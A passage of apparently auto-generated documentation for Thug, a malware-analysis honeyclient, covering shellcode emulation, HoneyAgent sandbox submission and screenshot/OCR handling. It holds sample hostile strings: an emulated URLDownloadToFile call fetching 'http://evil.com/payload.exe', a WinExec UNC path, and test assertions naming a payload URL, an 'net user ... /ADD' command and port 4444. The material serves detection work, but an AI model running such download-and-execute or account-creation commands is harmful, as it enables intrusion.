- [thug/DOM/JScriptEncode.py](thug/DOM/JScriptEncode.py)
- [thug/Encoding/Encoding.py](thug/Encoding/Encoding.py)

</details>



This page documents the shellcode detection and emulation subsystem in Thug, implemented in `thug/Analysis/shellcode/Shellcode.py`. It covers how raw shellcode is collected during analysis, emulated using one or more backends, and how identified payloads (downloaded URLs, executed commands) are extracted and fetched.

For information about how sample content is classified once fetched, see page [6](). For the logging subsystem that stores shellcode snippets and behavioral warnings, see page [7]().

---

## Overview

When Thug encounters exploit content during DOM traversal (via ActiveX overflow payloads, heap-spray buffers, etc.), binary shellcode strings are pushed into a queue. After DOM traversal completes, the `Shellcode` class drains that queue and emulates each shellcode using available backends to:

1. Produce an API call profile (for logging).
2. Identify and fetch `URLDownloadToFile` targets.
3. Identify and fetch `WinExec` UNC-path targets.

The module is conditionally enabled: at least one of `pylibemu` or `speakeasy` must be importable for any emulation to occur.

Sources: [thug/Analysis/shellcode/Shellcode.py:1-50]()

---

## Module Structure and Backends

**Title: Shellcode class — backends and availability**

```mermaid
graph TD
    SC["Shellcode\n(thug/Analysis/shellcode/Shellcode.py)"]
    SC --> PYL["pylibemu\nLIBEMU_MODULE flag"]
    SC --> SPE["speakeasy\nSPEAKEASY_MODULE flag"]
    PYL --> PYLCHECK["check_shellcode_pylibemu()"]
    SPE --> SPECHECK["check_shellcode_speakeasy()"]
    PYLCHECK --> PROFILE1["emu.emu_profile_output\n(decoded string)"]
    SPECHECK --> PROFILE2["se.get_report()\n(JSON report)"]
```

Sources: [thug/Analysis/shellcode/Shellcode.py:22-52]()

The `Shellcode.__init__` sets `self.enabled = any([PYLIBEMU_MODULE, SPEAKEASY_MODULE])`. If neither is installed, all calls to `check_shellcode` and `check_shellcodes` return immediately.

The ordered list of backend names lives in `Shellcode.modules`:

```
modules = ("pylibemu", "speakeasy")
```

`do_check_shellcode` iterates this tuple and calls `check_shellcode_<module>` for each backend that is callable — meaning both backends run in sequence if both are installed.

Sources: [thug/Analysis/shellcode/Shellcode.py:41-44](), [thug/Analysis/shellcode/Shellcode.py:249-255]()

---

## Shellcode Processing Pipeline

**Title: Full shellcode processing flow — `check_shellcodes` to URL fetch**

```mermaid
flowchart TD
    QUEUE["log.ThugLogging.shellcodes\n(set of raw shellcode strings)"]
    QUEUE -->|"pop()"| CS["check_shellcode(shellcode)"]
    CS --> BUILD["build_shellcode(s)\n→ bytes sc"]
    BUILD --> DO["do_check_shellcode(shellcode, sc)"]
    DO --> PYLIBEMU["check_shellcode_pylibemu(shellcode, sc)"]
    DO --> SPEAKEASY["check_shellcode_speakeasy(shellcode, sc)"]

    PYLIBEMU --> EMUPYL["pylibemu.Emulator.run(sc)"]
    EMUPYL --> PROFILE_PYL["emu.emu_profile_output\n(API call log)"]
    PROFILE_PYL --> LOG1["log_shellcode_profile('LIBEMU', profile)"]
    PROFILE_PYL --> CURL["check_URLDownloadToFile(emu)"]
    PROFILE_PYL --> CWEX["check_WinExec(emu)"]

    SPEAKEASY --> EMUSE["speakeasy.Speakeasy.run_shellcode()"]
    EMUSE --> PROFILE_SE["se.get_report()"]
    PROFILE_SE --> LOG2["log_shellcode_profile('SPEAKEASY', report)"]

    CURL --> RURL["retrieve_URLDownloadToFile(url)"]
    CWEX --> RWEX["retrieve_WinExec(url)"]

    RURL --> FETCH1["window._navigator.fetch(url,\nredirect_type='URLDownloadToFile')"]
    RWEX --> FETCH2["window._navigator.fetch(url,\nredirect_type='WinExec')"]
```

Sources: [thug/Analysis/shellcode/Shellcode.py:249-278](), [thug/Analysis/shellcode/Shellcode.py:187-247]()

---

## Shellcode Input: The `shellcodes` Queue

The `check_shellcodes` method drains `log.ThugLogging.shellcodes`, which is a Python `set`. Each element is a raw shellcode string (percent-encoded or plain bytes), added by exploit-triggering ActiveX or overflow handlers during DOM traversal.

```python
def check_shellcodes(self):
    while True:
        try:
            shellcode = log.ThugLogging.shellcodes.pop()
            self.check_shellcode(shellcode)
        except KeyError:
            break
```

The loop terminates when the set is empty. Duplicate shellcodes are implicitly deduplicated by the set structure before emulation begins.

Sources: [thug/Analysis/shellcode/Shellcode.py:272-278]()

---

## Shellcode Building: `build_shellcode`

Before emulation, raw shellcode strings (often JavaScript-encoded with `%uXXXX` Unicode escapes) must be converted to a `bytes` object.

| Input format | Handling |
|---|---|
| `%uXXXX` — Unicode escape | Bytes are extracted in little-endian order: `nextchar` then `currchar` |
| `"` (double quote) | Skipped |
| Any other character | Encoded as its raw ordinal value |

The result is `bytes(sc)` where `sc` is a list of integer byte values.

Sources: [thug/Analysis/shellcode/Shellcode.py:148-172]()

---

## pylibemu Backend

`check_shellcode_pylibemu` uses `pylibemu.Emulator` (wrapping libemu, an x86 shellcode emulator):

1. Creates `pylibemu.Emulator(enable_hooks=False)`.
2. Calls `emu.run(sc)` on the raw bytes.
3. Checks `emu.emu_profile_output` (decoded as UTF-8 string) — this contains a trace of Windows API calls made by the shellcode.
4. If a profile is produced: logs a snippet via `build_snippet`, logs the profile via `log_shellcode_profile`, then scans for `URLDownloadToFile` and `WinExec` patterns.
5. Calls `emu.free()` to release libemu memory.

The API profile is a semicolon-delimited text format like:

```
URLDownloadToFile(NULL, "http://evil.com/payload.exe", "local.exe", 0, NULL);
WinExec("\\\\192.168.1.1\\share\\run.exe", SW_SHOW);
```

Sources: [thug/Analysis/shellcode/Shellcode.py:187-205]()

---

## speakeasy Backend

`check_shellcode_speakeasy` uses the [speakeasy](https://github.com/mandiant/speakeasy) Windows emulator with API hooks:

| Hook registration | Method hooked |
|---|---|
| `se.add_api_hook(self.hook_URLDownloadToFile, "urlmon", "URLDownloadToFile*")` | `urlmon.URLDownloadToFile` (wildcard) |
| `se.add_api_hook(self.hook_WinExec, "kernel32", "WinExec")` | `kernel32.WinExec` |

Shellcode is loaded with `se.load_shellcode(None, speakeasy.arch.ARCH_X86, data=sc)` and executed with `se.run_shellcode(address)`. The hooks fire synchronously during emulation, calling `retrieve_URLDownloadToFile` or `retrieve_WinExec` with parameters parsed directly from the emulated call stack.

After execution, the full speakeasy report is logged via `log_shellcode_profile("SPEAKEASY", se.get_report())`.

Sources: [thug/Analysis/shellcode/Shellcode.py:207-247]()

---

## API Detection: URLDownloadToFile

Both backends detect `URLDownloadToFile` calls, but via different mechanisms:

**pylibemu (static profile scan):** `check_URLDownloadToFile(emu)` scans the text profile for the string `"URLDownloadToFile"`, then parses the URL from the second semicolon-separated segment's double-quoted argument:

```
profile.find("URLDownloadToFile") → split(";")[1].split('"')[1] → url
```

**speakeasy (live hook):** `hook_URLDownloadToFile(emu, api_name, func, params)` receives the parsed parameters directly:

```python
pCaller, szURL, szFileName, dwReserved, lpfnCB = params
self.retrieve_URLDownloadToFile(szURL)
```

`retrieve_URLDownloadToFile(url)` checks `log.ThugLogging.shellcode_urls` to avoid fetching the same URL twice, then calls `window._navigator.fetch(url, redirect_type="URLDownloadToFile", snippet=self.snippet)`. Fetch failures are recorded as behavioral warnings.

Sources: [thug/Analysis/shellcode/Shellcode.py:59-102](), [thug/Analysis/shellcode/Shellcode.py:207-215]()

---

## API Detection: WinExec

Similarly, `WinExec` calls are detected when the command argument is a UNC path (starting with `\\`).

**pylibemu (static profile scan):** `check_WinExec(emu)` finds `"WinExec"` in the profile text, extracts the first double-quoted argument, and checks for a `\\` prefix.

**speakeasy (live hook):** `hook_WinExec(emu, api_name, func, params)` receives `lpCmdLine` and splits it to find UNC paths starting with `\\`.

`retrieve_WinExec(url)` strips the leading `\\` and replaces backslashes with forward slashes before calling `window._navigator.fetch(url, redirect_type="WinExec", snippet=self.snippet)`.

Sources: [thug/Analysis/shellcode/Shellcode.py:104-146](), [thug/Analysis/shellcode/Shellcode.py:217-229]()

---

## Logging and Snippet Creation

**Title: Shellcode data recorded in ThugLogging**

```mermaid
graph LR
    SCMOD["Shellcode\n(check_shellcode_pylibemu /\ncheck_shellcode_speakeasy)"]
    SCMOD -->|"add_shellcode_snippet(shellcode,\n'Assembly', 'Shellcode',\nmethod='Static Analysis')"| SNIPPET["log.ThugLogging\n.shellcode_snippets"]
    SCMOD -->|"add_behavior_warn(description,\nsnippet, method='Static Analysis')"| BEHAVIOR["log.ThugLogging\n.behaviors"]
    SCMOD -->|"navigator.fetch(url,\nredirect_type='URLDownloadToFile')"| CONN["log.ThugLogging\n.connections"]
    SCMOD -->|"navigator.fetch(url,\nredirect_type='WinExec')"| CONN
    SCMOD -->|"shellcode_urls.add(url)"| DEDUP["log.ThugLogging\n.shellcode_urls"]
```

- `build_snippet` calls `log.ThugLogging.add_shellcode_snippet` with content type `"Assembly"`, tag `"Shellcode"`, and method `"Static Analysis"`.
- `log_shellcode_profile` formats `"[{module}][Shellcode Profile] {profile}"` and passes it to `log.ThugLogging.add_behavior_warn`.
- `self.snippet` is stored on the instance and passed to all subsequent logging calls within a single shellcode analysis run, linking the profile and fetch events back to the originating snippet.
- `log.ThugLogging.shellcode_urls` is a set that persists across all shellcode runs within a session, preventing duplicate network fetches.

Sources: [thug/Analysis/shellcode/Shellcode.py:174-186](), [thug/Analysis/shellcode/Shellcode.py:59-79](), [thug/Analysis/shellcode/Shellcode.py:104-118]()

---

## Integration with the Analysis Engine

The `Shellcode` class is instantiated once per Thug session as part of `ThugLogging`. It accesses the current `Window` object through `log.DFT.window`, which provides the `_navigator` used to make downstream HTTP requests for identified payload URLs.

The `window` property:

```python
@property
def window(self):
    return log.DFT.window
```

This means shellcode-initiated fetches go through the same `Navigator.fetch` → `HTTPSession` pipeline as any other Thug HTTP request, and are subject to the same redirect tracking, logging, and MIME-based content handling (see page [4.3]() and page [5.3]()).

Sources: [thug/Analysis/shellcode/Shellcode.py:55-57]()

---

## Installation

The shellcode analysis subsystem is an optional dependency group. To install:

```
pip install thug[shellcode]
```

This installs `pylibemu` (which also requires the system library `libemu`). `speakeasy` must be installed separately. If neither is installed, `Shellcode.enabled` is `False` and `check_shellcodes` returns immediately without processing.

See page [2.1]() for full dependency installation details.

---

## Test Coverage

Functional tests in `tests/functional/test_exploits.py` verify end-to-end shellcode detection by running exploit HTML samples through a full `ThugAPI` session and asserting that expected strings appear in log output.

| Test | Key assertions |
|---|---|
| `test_GLIEDown2` | `URLDownloadToFile`, `http://www.baiduuo.cn/123/ok.exe`, `WinExec` |
| `test_SSReaderPdg2_LoadPage` | `LoadLibraryA`, `URLDownloadToFile`, `WinExec`, `ExitThread` |
| `test_22196` | `WinExec`, `ExitThread`, `calc.exe` |
| `test_4903` | `WinExec`, `cmd.exe /c net user sun tzu /ADD ...` |
| `test_Gogago2` | `WinExec`, `192.168.0.1`, `GetVersion`, `ExitProcess` |
| `test_4250` | `LoadLibraryA`, `port = 4444`, `CreateProcess`, `cmd` |

These tests use the `do_perform_test` helper which instantiates `ThugAPI`, sets `win7ie90` as the user agent, enables JSON and features logging, and runs `run_local` on a sample file.

Sources: [tests/functional/test_exploits.py:1-45](), [tests/functional/test_exploits.py:584-593](), [tests/functional/test_exploits.py:806-816]()

---

# Page: HoneyAgent Integration

# HoneyAgent Integration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [thug/Analysis/awis/AWIS.py](thug/Analysis/awis/AWIS.py)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/Analysis/context/ContextAnalyzer.py](thug/Analysis/context/ContextAnalyzer.py)
- [thug/Analysis/context/__init__.py](thug/Analysis/context/__init__.py)
- [thug/Analysis/favicon/Favicon.py](thug/Analysis/favicon/Favicon.py)
- [thug/Analysis/favicon/__init__.py](thug/Analysis/favicon/__init__.py)
- [thug/Analysis/honeyagent/HoneyAgent.py](thug/Analysis/honeyagent/HoneyAgent.py)
- [thug/Analysis/screenshot/Screenshot.py](thug/Analysis/screenshot/Screenshot.py)
- [thug/Analysis/shellcode/Shellcode.py](thug/Analysis/shellcode/Shellcode.py)

</details>



This page documents the `HoneyAgent` module in Thug: how it is configured, how it submits Java applet samples to a remote sandbox, how it processes the resulting report, and how findings flow into the logging subsystem.

This page covers only the Thug-side integration code. For general configuration file structure and path precedence, see [Configuration](#2.2). For how the MongoDB `honeyagent` collection is structured, see [MongoDB Logging](#7.1). For the logging subsystem that receives HoneyAgent findings, see [Logging System](#7).

---

## Background

HoneyAgent is an external Java sandbox server. It intercepts class loading and JNI/JVMTI function calls made by a submitted Java applet, producing a JSON report that includes:

- A trace of function calls and their parameters
- Files dropped by the applet during execution (base64-encoded in the JSON response)
- YARA rule matches against the applet's behavior

Thug acts as a client to this service: when a Java applet sample (`.jar`) is encountered during DOM analysis, Thug POSTs it to the configured HoneyAgent daemon, then processes the response.

> **Security note:** HoneyAgent should be run in a dedicated, isolated VM. The OVA image described in the project documentation is pre-configured for this purpose.

---

## Configuration

HoneyAgent is configured in `thug.conf` under the `[honeyagent]` section.

```ini
[honeyagent]
enable:     true
scanurl:    http://192.168.56.101:8000
```

| Key       | Type    | Description                                       |
|-----------|---------|---------------------------------------------------|
| `enable`  | boolean | Enables or disables HoneyAgent submission         |
| `scanurl` | string  | Full URL of the HoneyAgent daemon HTTP endpoint   |

The configuration is read during `HoneyAgent.__init_config()` [thug/Analysis/honeyagent/HoneyAgent.py:37-51](). If `thug.conf` does not exist, or if `enable` is `false`, `self.enabled` is set to `False` and submission is skipped.

Additionally, the `-k` / `--no-honeyagent` CLI flag sets `log.ThugOpts.honeyagent` to `False` at runtime, bypassing HoneyAgent even when it is enabled in the config file. Both conditions are checked inside the `analyze` method [thug/Analysis/honeyagent/HoneyAgent.py:112-126]().

Sources: `thug/Analysis/honeyagent/HoneyAgent.py`, `docs/source/configuration.rst`

---

## The `HoneyAgent` Class

The entire integration is implemented in a single class at [thug/Analysis/honeyagent/HoneyAgent.py:30-126]().

**Key attributes set during `__init__`:**

| Attribute      | Default | Description                                     |
|----------------|---------|-------------------------------------------------|
| `self.enabled` | `True`  | Set to `False` if config is missing or disabled |
| `self.opts`    | `{}`    | Populated with `enable` and `scanurl` from conf |

**Methods summary:**

| Method               | Signature                                  | Role                                              |
|----------------------|--------------------------------------------|---------------------------------------------------|
| `__init_config`      | `(self)`                                   | Reads `thug.conf`, sets `enabled` and `opts`      |
| `submit`             | `(self, data, sample, params)`             | POSTs the sample binary to the HoneyAgent server  |
| `save_report`        | `(self, response, basedir, sample)`        | Persists the JSON report via ThugLogging          |
| `save_dropped`       | `(self, response, basedir, sample)`        | Extracts and stores base64-decoded dropped files  |
| `dump_yara_analysis` | `(self, result, sample)`                   | Logs YARA rule matches from the result dict       |
| `analyze`            | `(self, data, sample, basedir, params)`    | Orchestrates the full submission and processing   |

Sources: `thug/Analysis/honeyagent/HoneyAgent.py`

---

## Analysis Flow

**Diagram: HoneyAgent.analyze() execution flow**

```mermaid
flowchart TD
    CALLER["Caller (DFT applet handler)"]
    ANALYZE["HoneyAgent.analyze(data, sample, basedir, params)"]
    CHECK1{"self.enabled?"}
    CHECK2{"log.ThugOpts.honeyagent?"}
    SUBMIT["HoneyAgent.submit(data, sample, params)\nHTTP POST to scanurl"]
    SAVEREPORT["HoneyAgent.save_report(response, basedir, sample)\nlog.ThugLogging.log_honeyagent()"]
    SAVEDROPPED["HoneyAgent.save_dropped(response, basedir, sample)\nDecode base64 files\nlog.ThugLogging.store_content()\nlog.ThugLogging.log_file()"]
    YARA["HoneyAgent.dump_yara_analysis(result, sample)\nlog.warning() for each match"]
    DONE["Return"]
    SKIP["Return (no-op)"]

    CALLER --> ANALYZE
    ANALYZE --> CHECK1
    CHECK1 -- "False" --> SKIP
    CHECK1 -- "True" --> CHECK2
    CHECK2 -- "False" --> SKIP
    CHECK2 -- "True" --> SUBMIT
    SUBMIT --> SAVEREPORT
    SAVEREPORT --> SAVEDROPPED
    SAVEDROPPED --> YARA
    YARA --> DONE
```

Sources: `thug/Analysis/honeyagent/HoneyAgent.py:112-126`

---

## Sample Submission

The `submit` method [thug/Analysis/honeyagent/HoneyAgent.py:94-110]() handles the HTTP interaction with the HoneyAgent daemon:

1. Writes the sample binary to a temporary file named after its MD5 hash (`tempfile.gettempdir() / md5`).
2. Opens the file and constructs a `files` dict using the MD5 as the filename field.
3. Calls `requests.post(self.opts["scanurl"], files=files, params=params, timeout=10)`.
4. Logs a warning if the response is successful (`response.ok`).
5. Removes the temporary file before returning the `response` object.

The `params` dict is passed through from the caller and can carry additional metadata. If `params` is `None`, it is replaced with an empty dict before submission.

Sources: `thug/Analysis/honeyagent/HoneyAgent.py:94-110`

---

## Report Persistence

`save_report` [thug/Analysis/honeyagent/HoneyAgent.py:53-55]() computes the log directory as:

```
<basedir>/analysis/honeyagent/
```

It then calls `log.ThugLogging.log_honeyagent(log_dir, sample, response.text)`, passing the raw JSON text of the HoneyAgent response. This method dispatches to all active logging backends. The MongoDB backend stores the report in the `honeyagent` collection with the following schema:

```json
{
    "analysis_id": "<Analysis ID>",
    "sample_id":   "<Sample ObjectID from samples collection>",
    "report":      "<HoneyAgent JSON report>"
}
```

When file logging is enabled, a JSON file named `<md5>.json` is written under the `analysis/honeyagent/` subdirectory of the analysis log directory.

Sources: `thug/Analysis/honeyagent/HoneyAgent.py:53-55`, `docs/source/logging.rst:251-263`, `docs/source/configuration.rst`

---

## Dropped File Extraction

`save_dropped` [thug/Analysis/honeyagent/HoneyAgent.py:57-79]() parses the JSON response body and extracts any files the applet dropped during sandbox execution.

The expected response structure is:

```json
{
    "result": {
        "files": {
            "<filename>": "<base64-encoded content>",
            ...
        },
        "yara": { ... }
    }
}
```

Processing steps:

1. Calls `response.json()` to decode the response body.
2. Extracts `result["files"]` — a dict mapping filename to base64 content.
3. For each file:
   - Logs a warning: `[HoneyAgent][<md5>] Dropped sample <basename>`
   - Decodes the base64 content with `base64.b64decode`.
   - Calls `log.ThugLogging.store_content(log_dir, basename, data)` to persist to disk (when file logging is active). The directory used is `<basedir>/analysis/honeyagent/dropped/`.
   - Calls `log.ThugLogging.log_file(data)` to pass the raw content through the logging/classification pipeline.
4. Returns the `result` dict for use by `dump_yara_analysis`.

Sources: `thug/Analysis/honeyagent/HoneyAgent.py:57-79`

---

## YARA Result Processing

`dump_yara_analysis` [thug/Analysis/honeyagent/HoneyAgent.py:81-93]() reads the `yara` key from the result dict. The expected structure is:

```json
{
    "yara": {
        "heuristics": [
            { "rule": "CreatesNewProcess" },
            { "rule": "WritesMZFile" }
        ]
    }
}
```

For each category key (e.g. `"heuristics"`) and each match entry within it, Thug emits a warning log line:

```
[HoneyAgent][<md5>] Yara <category> rule <rulename> match
```

This is purely informational logging; YARA results from HoneyAgent are not fed into Thug's own YARA classifier pipeline (see [Content Classification](#6)).

Sources: `thug/Analysis/honeyagent/HoneyAgent.py:81-93`

---

## Integration with ThugLogging

**Diagram: HoneyAgent data flows into logging subsystem**

```mermaid
flowchart LR
    HA["HoneyAgent"]

    subgraph "ThugLogging calls"
        LH["log_honeyagent(log_dir, sample, report_text)"]
        SC["store_content(log_dir, basename, data)"]
        LF["log_file(data)"]
    end

    subgraph "Logging Backends"
        MONGO["MongoDB\nhoneyagent collection"]
        FILELOG["File Logging\nanalysis/honeyagent/<md5>.json\nanalysis/honeyagent/dropped/<file>"]
    end

    HA -- "JSON report" --> LH
    HA -- "dropped file bytes" --> SC
    HA -- "dropped file bytes" --> LF

    LH --> MONGO
    LH --> FILELOG
    SC --> FILELOG
    LF --> MONGO
```

Sources: `thug/Analysis/honeyagent/HoneyAgent.py`, `docs/source/logging.rst`

---

## Disabling HoneyAgent

HoneyAgent submission can be disabled through two independent mechanisms:

| Mechanism              | How                                                   | Effect                                        |
|------------------------|-------------------------------------------------------|-----------------------------------------------|
| Configuration file     | Set `enable: false` in `[honeyagent]` section of `thug.conf` | `self.enabled = False` at object init time |
| Missing config file    | `thug.conf` absent                                    | `self.enabled = False` at object init time    |
| CLI flag               | `-k` / `--no-honeyagent`                              | `log.ThugOpts.honeyagent = False` at runtime  |

Both `self.enabled` and `log.ThugOpts.honeyagent` must be truthy for submission to proceed. The `analyze` method checks both at [thug/Analysis/honeyagent/HoneyAgent.py:113-116]().

Sources: `thug/Analysis/honeyagent/HoneyAgent.py:31-51`, `docs/source/configuration.rst`, `docs/source/usage.rst`

---

## Example Session Output

The following shows what Thug logs when HoneyAgent successfully processes an applet:

```
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Sample submitted
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Dropped sample uAzpYJRZ.exe
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Dropped sample IixfXAb.class
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Dropped sample ArIBNUkvAi.dat
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Yara heuristics rule CreatesNewProcess match
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Yara heuristics rule WritesMZFile match
[HoneyAgent][1b3354f594522ff32791c278f50f2efa] Yara heuristics rule WritesExeFile match
```

The resulting file layout under the analysis log directory (when file logging is enabled):

```
analysis/honeyagent/
    1b3354f594522ff32791c278f50f2efa.json
    dropped/
        uAzpYJRZ.exe
        IixfXAb.class
        ArIBNUkvAi.dat
```

Sources: `docs/source/configuration.rst`

---

# Page: Screenshot and Image Processing

# Screenshot and Image Processing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/functional/test_brokenurl.py](tests/functional/test_brokenurl.py)
- [tests/functional/test_image_processing.py](tests/functional/test_image_processing.py)
- [tests/functional/test_mimehandler.py](tests/functional/test_mimehandler.py)
- [tests/functional/test_screenshot.py](tests/functional/test_screenshot.py)
- [tests/samples/misc/testInsertAdjacentHTML5.html](tests/samples/misc/testInsertAdjacentHTML5.html)
- [thug/Analysis/awis/AWIS.py](thug/Analysis/awis/AWIS.py)
- [thug/Analysis/context/ContextAnalyzer.py](thug/Analysis/context/ContextAnalyzer.py)
- [thug/Analysis/context/__init__.py](thug/Analysis/context/__init__.py)
- [thug/Analysis/favicon/Favicon.py](thug/Analysis/favicon/Favicon.py)
- [thug/Analysis/favicon/__init__.py](thug/Analysis/favicon/__init__.py)
- [thug/Analysis/honeyagent/HoneyAgent.py](thug/Analysis/honeyagent/HoneyAgent.py)
- [thug/Analysis/screenshot/Screenshot.py](thug/Analysis/screenshot/Screenshot.py)
- [thug/Analysis/shellcode/Shellcode.py](thug/Analysis/shellcode/Shellcode.py)
- [thug/DOM/MIMEHandler.py](thug/DOM/MIMEHandler.py)
- [thug/DOM/W3C/HTML/Dataset.py](thug/DOM/W3C/HTML/Dataset.py)
- [thug/DOM/W3C/HTML/HTMLBodyElement.py](thug/DOM/W3C/HTML/HTMLBodyElement.py)
- [thug/DOM/W3C/HTML/HTMLElement.py](thug/DOM/W3C/HTML/HTMLElement.py)

</details>



This page documents two distinct image-related subsystems in Thug: **screenshot generation** (rendering HTML pages to PDF via `weasyprint`) and **image OCR processing** (extracting text from downloaded images via `pytesseract`). Both subsystems are optional, gated by runtime availability of their respective third-party libraries.

For details on how the `MIMEHandler` dispatches to image handlers as part of broader MIME-type routing, see [5.3](#5.3). For how `log_screenshot` and `log_image_ocr` persist data across MongoDB, JSON, and file backends, see [7](#7).

---

## Overview

| Subsystem | Source File | Library Dependency | Output Destination |
|---|---|---|---|
| Screenshot generation | `thug/Analysis/screenshot/Screenshot.py` | `weasyprint` | `ThugLogging.log_screenshot` |
| Image OCR | `thug/DOM/MIMEHandler.py` | `PIL`, `pytesseract` | `ThugLogging.log_image_ocr`, `ImageClassifier` |
| Image PyHook | `thug/DOM/MIMEHandler.py` | user-supplied | caller-defined |

Both subsystems are independently enabled/disabled at runtime. Neither raises an error if its dependency is missing — instead, a module-level flag (`WEASYPRINT_MODULE`, `OCR_ENABLED`) is set to `False` and the subsystem silently disables itself.

**Component-to-file map:**

```mermaid
graph LR
    subgraph "Analysis Modules"
        SS["Screenshot\nthug/Analysis/screenshot/Screenshot.py"]
    end

    subgraph "MIME Dispatch Layer"
        MH["MIMEHandler\nthug/DOM/MIMEHandler.py"]
    end

    subgraph "External Libraries"
        WP["weasyprint"]
        PIL["PIL.Image"]
        PT["pytesseract"]
    end

    subgraph "Logging & Classification"
        TL["ThugLogging.log_screenshot\nThugLogging.log_image_ocr"]
        IC["ImageClassifier.classify"]
    end

    SS --> WP
    SS --> TL
    MH --> PIL
    MH --> PT
    MH --> TL
    MH --> IC
```

Sources: [thug/Analysis/screenshot/Screenshot.py:1-51](), [thug/DOM/MIMEHandler.py:31-37](), [thug/DOM/MIMEHandler.py:289-300]()

---

## Screenshot Generation

### `Screenshot` Class

[thug/Analysis/screenshot/Screenshot.py:15-50]()

The `Screenshot` class is instantiated once per analysis session. Its constructor sets `self.enable = WEASYPRINT_MODULE`, meaning screenshot capability is disabled when `weasyprint` is not installed.

```
class Screenshot:
    content_types = ("text/html",)
    enable: bool   # set from WEASYPRINT_MODULE at import time
```

The class restricts its operation to `text/html` responses only. It will not attempt to screenshot binary content, images, or JavaScript responses.

### `run()` Method

The `run(window, url, response, ctype)` method is the single entry point.

**Screenshot generation flow:**

```mermaid
flowchart TD
    caller["DFT or HTTPSession caller"] --> run["Screenshot.run(window, url, response, ctype)"]
    run --> g1{"self.enable &&\nThugOpts.screenshot?"}
    g1 --> |"No"| noop1["return (no-op)"]
    g1 --> |"Yes"| g2{"ctype.startswith\n('text/html')?"}
    g2 --> |"No"| noop2["return (no-op)"]
    g2 --> |"Yes"| parse["bs4.BeautifulSoup\n(response.content, 'html5lib')"]
    parse --> norm["normalize img[src] URLs\nHTTPSession.normalize_url(window, src)"]
    norm --> render["weasyprint.HTML(string=content)\n  .render()\n  .write_pdf(BytesIO)"]
    render --> log["ThugLogging.log_screenshot(url, pdf_bytes)"]
    render --> |"Exception"| warn["log.warning('[SCREENSHOT] Error: ...')"]
```

Sources: [thug/Analysis/screenshot/Screenshot.py:21-50]()

**Key steps in `run()`:**

1. **Guard checks** — exits immediately if `weasyprint` is unavailable or `ThugOpts.screenshot` is `False`.
2. **Content-type check** — only processes `text/html`; other content types (images, PDFs, etc.) are ignored.
3. **HTML parsing** — parses `response.content` using `bs4.BeautifulSoup` with the `html5lib` parser for maximum compatibility.
4. **Image URL normalization** — iterates all `<img>` tags and calls `log.HTTPSession.normalize_url(window, src)` to resolve relative `src` attributes to absolute URLs. This ensures `weasyprint` can fetch embedded images during rendering.
5. **PDF rendering** — calls `weasyprint.HTML(string=content).render().write_pdf(screenshot)` using an in-memory `io.BytesIO` buffer.
6. **Logging** — passes the raw PDF bytes to `log.ThugLogging.log_screenshot(url, screenshot.read())`.

### ThugAPI Controls

The `ThugAPI` exposes the following methods to control screenshot behavior:

| Method | Effect |
|---|---|
| `enable_screenshot()` | Sets `ThugOpts.screenshot = True` |
| `disable_screenshot()` | Sets `ThugOpts.screenshot = False` |

These are demonstrated in the functional test at [tests/functional/test_screenshot.py:16-39]().

---

## Image OCR Processing

OCR processing is handled entirely within `MIMEHandler` and activates when an HTTP response has an image MIME type (`image/bmp`, `image/gif`, `image/jpeg`, `image/png`, `image/tiff`).

### Module-Level Flag: `OCR_ENABLED`

[thug/DOM/MIMEHandler.py:31-37]()

```python
OCR_ENABLED = True

try:
    from PIL import Image
    import pytesseract
except ImportError:
    OCR_ENABLED = False
```

If either `PIL` or `pytesseract` is missing, `OCR_ENABLED` is set to `False`. The `register_image_handlers()` method then sets `self.image_ocr_enabled = OCR_ENABLED`.

### Image Handler Registration

[thug/DOM/MIMEHandler.py:289-299]()

`register_image_handlers()` is called during `MIMEHandler.__init__()` and maps the following MIME types:

| MIME Type | Handler |
|---|---|
| `image/bmp` | `handle_image` |
| `image/gif` | `handle_image` |
| `image/jpeg` | `handle_image` |
| `image/png` | `handle_image` |
| `image/tiff` | `handle_image` |
| `image/svg+xml` | `handle_svg_xml` (separate, script execution path) |

It also sets `self.image_hook_enabled = False` initially and `self.mimehandler_pyhooks = MIMEHANDLER_PYHOOKS_REQUIRED` to signal that PyHooks should be checked on first use.

### OCR Processing Flow

**Image OCR data flow (code entities):**

```mermaid
flowchart TD
    fetch["HTTPSession.fetch()"] --> |"image/* response"| get_handler["MIMEHandler.get_handler(ctype)"]
    get_handler --> |"first call: init_pyhooks()"| init_hooks["MIMEHandler.init_pyhooks()"]
    init_hooks --> |"sets image_hook_enabled"| handle_image
    get_handler --> handle_image["MIMEHandler.handle_image(url, content)"]

    handle_image --> g1{"ThugOpts.image_processing?"}
    g1 --> |"False"| ret1["return False"]
    g1 --> |"True"| g2{"image_ocr_enabled ||\nimage_hook_enabled?"}
    g2 --> |"False"| ret2["return False"]
    g2 --> |"True, len check"| g3{"len(content) >= MIN_IMG_FILE_SIZE?"}
    g3 --> |"False"| ret3["return False"]
    g3 --> |"True, OCR"| perform_ocr["perform_ocr_analysis(url, content)"]
    g3 --> |"True, hook"| hook["handle_image_hook(url, content)"]

    perform_ocr --> open_img["PIL.Image.open(BytesIO(content))"]
    open_img --> do_ocr["do_perform_ocr_analysis(url, img)"]
    do_ocr --> |"failed"| convert["do_perform_ocr_analysis(url, img.convert())"]
    do_ocr --> tess["pytesseract.image_to_string(img)"]
    tess --> |"result non-empty"| log_ocr["ThugLogging.log_image_ocr(url, ocr_result)"]
